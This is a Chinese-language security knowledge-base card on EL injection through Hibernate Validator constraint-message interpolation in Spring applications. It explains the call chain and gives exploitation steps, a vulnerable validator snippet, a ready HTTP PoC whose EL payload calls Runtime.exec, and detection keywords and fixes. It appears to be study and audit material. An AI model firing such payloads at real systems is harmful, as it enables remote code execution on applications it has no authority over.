---
id: web-java-expression-bean-validation-message-interpolation-el-rce
title: Bean Validation 错误消息 EL 注入：自定义 ConstraintValidator 把用户属性拼进 constraint violation 模板，${} 被 EL 求值执行
type: scenario
domain: web
path: web/java/expression
technique: bean-validation-message-interpolation-el-injection
aliases:
- Bean Validation RCE
- 参数验证 EL 注入
- ConstraintViolationWithTemplate
- Hibernate Validator 消息插值
- AbstractMessageInterpolator 注入
- '@Valid EL 注入'
- 错误消息模板注入
tags:
- java
- spring
- bean-validation
- hibernate-validator
- el-injection
- ssti
- rce
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V854
  verified_at: '2026-11-16T10:17:20+08:00'
  notes: 已对照原文与28图核对：图1依赖、图2 MethodArgumentNotValidException 抛出、图3错误消息回显、图4 EL payload 执行（ProcessImpl@80adca，计算器弹出）、图5 buildConstraintViolationWithTemplate 拼接、图6-8 addConstraintFailure/interpolate 调用链、图9-11 规范6.3.1.1第5步与 AbstractMessageInterpolator 参数/EL两段插值、ElTermResolver ValueExpression.getValue。卡中 payload 与原文逐字符一致。demo 的 Hibernate Validator 6.1.2.Final 仅为示例依赖，未设 affected_versions（正确）。dedup 候选为 SpEL/JNDI 等其他链，非同链；dup-scan 无 pair。未实际复现。
---

## 一句话结论

使用 Bean Validation 的应用里，如果自定义 `ConstraintValidator` 把用户可控的 Bean 属性拼进 `context.buildConstraintViolationWithTemplate("invalid ip :" + message)`，Hibernate Validator 在生成违规消息时会执行消息插值，其中 `${...}` 作为 EL 表达式交给 `SimpleELContext`/`ValueExpression.getValue` 求值；请求参数里注入 `${''.getClass().forName('java.lang.Runtime')...exec(...)}` 即可在验证阶段触发任意 Java 代码执行（原文演示弹出计算器）。

## 原理

- **JSR 303/380 验证流程**：Spring MVC 的 `@Valid @RequestBody` 在绑定参数时由 `DataBinder.validate` 触发 Bean Validation；校验失败抛出 `MethodArgumentNotValidException`，业务侧常用 `@ExceptionHandler` 把 `fieldError.getDefaultMessage()` 放进响应，导致违规消息回显。
- **消息模板可控**：自定义校验器 `IpAddressValidator.isValid(value, context)` 在失败时调用 `context.disableDefaultConstraintViolation()` 与 `context.buildConstraintViolationWithTemplate("invalid ip :" + message).addConstraintViolation()`。一旦 `message` 来自请求属性（原文是 IP 字符串本身），违规消息模板就完全由攻击者控制。
- **插值执行**：`AbstractValidationContext.addConstraintFailure → interpolate → MessageSourceMessageInterpolator → LocaleContextMessageInterpolator → ResourceBundleMessageInterpolator → AbstractMessageInterpolator.interpolateMessage`；`interpolateMessage` 检测到消息含 `{` 时，先做参数插值（`{}`），再做 EL 插值（`${}`），token 类型为 `InterpolationTermType.EL`，最终 `ResourceBundleMessageInterpolator.interpolate` 调用 `InterpolationTerm` 与 `ElTermResolver`，在 `bindContextValues` 后用 `ValueExpression.getValue(elContext)` 执行表达式。
- **规范依据**：Bean Validation 规范 6.3.1.1 的默认消息插值算法第 5 步明确「message expressions are extracted from the message string and evaluated using Expression Language」——消息模板本来就是 EL 求值面，把用户输入拼进模板等于把输入交给 EL。
- **利用形态**：先提交非法 `ipAddress` 观察响应是否原样回显（如 `{"ipAddress":"invalid ip :127.0.0.256大于255"}`）；再提交 `${2*3*3}` 等表达式观察是否被求值；最后换成 Runtime 调用链执行命令。原文 payload 为 `${''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'calc.exe')}`，计算器成功启动。
- **为什么常见**：参数校验框架鼓励在验证器里生成人性化错误消息，而「把不合法的值原样写进错误消息」是最自然的写法；框架又默认支持 EL 消息表达式，两者叠加形成 SSTI 式的 EL 注入。
- **影响边界**：需要目标把违规消息返回或记录到可观测位置；EL 引擎可访问的类/方法取决于容器与版本，JDK 内置 EL 通常能完成反射调用。若直接回显不可见，可用时间/报错/外带方式确认。

## 触发条件

- 应用使用 Bean Validation（Hibernate Validator 为常见实现），Controller 对用户可控 Bean 使用 `@Valid`/`@Validated`。
- 存在自定义 `ConstraintValidator`（或可配置的约束 message）把用户属性拼进 `buildConstraintViolationWithTemplate`/约束注解的 message 模板。
- 校验失败后的错误消息会返回给客户端或写入攻击者可读的日志/响应。
- EL 引擎可用（Spring Boot 内嵌 Tomcat/Jetty 默认具备）。

## 利用步骤

1. 找到带 `@Valid` 的接口与可校验字段，提交非法值，观察响应错误消息是否包含原值。
2. 提交 `${2*3*3}` 作为字段值，若响应消息出现 `18`，确认 EL 插值执行。
3. 将字段值替换为 Runtime 执行链（原文为弹出计算器），或 `ProcessBuilder` 执行系统命令。
4. 命令结果回显可用时直接读取；无回显时可改用 DNS/HTTP 外带、写文件或时间盲测。
5. 复核是否会触发多次校验/多次执行，选择稳定的触发字段。

## PoC

```http
POST /validateBody HTTP/1.1
Host: target:8080
Content-Type: application/json

{"numberBetweenOneAndTen":1,"ipAddress":"${''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'calc.exe')}"}
```

```text
响应中的违规消息会变成：
{"ipAddress":"invalid ip :java.lang.ProcessImpl@80adca不匹配","id":"不能为null"}
```

```java
// 漏洞校验器形态（原文 demo）
public boolean isValid(String value, ConstraintValidatorContext context) {
    ...
    if (!isValid) {
        context.disableDefaultConstraintViolation();
        context.buildConstraintViolationWithTemplate("invalid ip :" + message) // message 含用户输入
               .addConstraintViolation();
    }
    return isValid;
}
```

## 变体与关联

- 任何「把请求值拼进约束消息」的写法都等价：自定义验证器、约束注解的 `message = "..." + value`、DTO 字段上的动态消息等；检查点是有没有 `buildConstraintViolationWithTemplate` 或 message 插值流入用户输入。
- 产品化案例：Nexus Repository Manager 的 `RolesExistValidator` 把 `roles` 拼进 `Missing roles: ` 模板，见 [[web-java-component-nexus-cve-2018-16621-roles-bean-validation-el-injection]]；其后的 `$\A{...}` 绕过与 Hibernate Validator 解析器缺陷见 [[web-java-component-nexus-cve-2020-10204-hibernate-validator-escaped-el-bypass]]。
- 同类 EL/JEXL/SpEL 注入：[[web-java-expression-el-injection-bufferedinputstream-buf-echo]]、[[web-java-expression-el-no-quote-tochars-string-construction-bypass]]；本卡的特殊点在于入口是**参数校验框架的错误消息插值**，而不是模板引擎或表达式参数。
- 与 Thymeleaf SSTI 的关系：消息插值同样是把 `${}` 交给 EL，审计思路与模板注入一致。

## 检测与防御

- **修复**：不要把用户输入拼进约束消息模板。需要回显原值时使用消息参数占位 `{value}` 并 `addMessageParameter`，而不是字符串拼接；或对用户值中的 `${`、`{`、`}`、`#` 做转义/剥离。
- **库侧**：升级 Hibernate Validator 到包含 CVE-2020-10693 修复的版本（6.0.15+ / 6.1.x 对应修复版本），并确认自定义 message interpolator 的行为。
- **最小化回显**：错误响应中只返回固定的错误码/字段名，不返回原始消息模板；日志同样注意不要原样落用户输入。
- **检测**：请求字段中出现 `${`、`#{}`、`getClass`、`forName`、`Runtime`、`ProcessBuilder` 等特征；错误响应回显的表达式结果（如算术值）与请求值不一致；同一接口短时间多次表达式测试。
- **响应**：确认 EL 执行后按 RCE 处置，排查同时段命令执行、进程创建与文件写入，轮换应用密钥。
